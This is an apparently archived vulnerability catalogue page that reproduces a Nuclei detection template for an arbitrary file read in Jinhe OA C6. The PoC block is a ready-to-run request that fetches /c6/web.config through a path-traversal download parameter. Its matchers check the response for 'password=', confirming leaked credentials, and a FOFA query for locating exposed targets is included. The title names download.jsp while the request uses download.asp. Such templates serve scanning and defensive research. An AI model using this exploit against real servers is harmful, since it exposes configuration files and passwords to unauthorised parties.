---
title: 'jinhe-oa-c6-lfi: Jinhe OA C6 download.jsp - Arbitary File Read'
cve: ''
severity: 高危
type: ''
vendor: 金和
product: jinhea c6
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/jinhe/jinhe-oa-c6-lfi.yaml
biupoc_url: https://poc.biu.life/ti/xUmqP3VE7BE-eA6wogTvg7hZRl7mcenCw8GCCJtHw5ZW8GvT15sTOWn1HlfCuQsCgPIakAwZ1noKsiWpkaHID1cCKJCYyxLjjoifv8uFI71StYmn
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E9%87%91%E5%92%8COA-C6-download.jsp-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/emadshanab/goby-poc1/blob/goby-poc/JinHe_OA_C6_download.jsp_Arbitrary_fileread.json
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/jinhe/jinhe-oa-c6-uploadfiledownloadnew-fileread.yaml
- https://github.com/emadshanab/Goby_POC10/blob/main/README.md
---

# jinhe-oa-c6-lfi: Jinhe OA C6 download.jsp - Arbitary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/xUmqP3VE7BE-eA6wogTvg7hZRl7mcenCw8GCCJtHw5ZW8GvT15sTOWn1HlfCuQsCgPIakAwZ1noKsiWpkaHID1cCKJCYyxLjjoifv8uFI71StYmn) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：jinhea c6
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is an arbitrary file read vulnerability in Jinhe OA C6 download.jsp file, through which an attacker can obtain sensitive information in the server

## PoC

```yaml
id: jinhe-oa-c6-lfi

info:
  name: Jinhe OA C6 download.jsp - Arbitary File Read
  author: SleepingBag945
  severity: high
  description: |
    There is an arbitrary file read vulnerability in Jinhe OA C6 download.jsp file, through which an attacker can obtain sensitive information in the server
  classification:
    cwe-id: CWE-22,CWE-73
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="金和网络-金和OA"
  tags: jinhe,lfi,misconfig,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/C6/Jhsoft.Web.module/testbill/dj/download.asp?filename=/c6/web.config'

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body,"<configuration>") && contains(body,"password=")'
          - 'contains(header,"filename=") && contains(header,"application/octet-stream")'
        condition: and
# digest: 4b0a00483046022100be24fcc1811eacaf4c147b5cf67b9d66bb1452a4d6ea3a9412104da99fa04d1b0221008e72636fe4b508dcd7a0afd0654ca67e7343db6a342b85d06e3ed5f8478aae2b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_jinhe-oa-c6-lfi-jinhe-oa-c6-download-jsp-arbitary-file-read.yaml`](../../pocs/2025/2025_jinhe-oa-c6-lfi-jinhe-oa-c6-download-jsp-arbitary-file-read.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/jinhe/jinhe-oa-c6-lfi.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E9%87%91%E5%92%8COA-C6-download.jsp-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/emadshanab/goby-poc1/blob/goby-poc/JinHe_OA_C6_download.jsp_Arbitrary_fileread.json
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/jinhe/jinhe-oa-c6-uploadfiledownloadnew-fileread.yaml
- https://github.com/emadshanab/Goby_POC10/blob/main/README.md
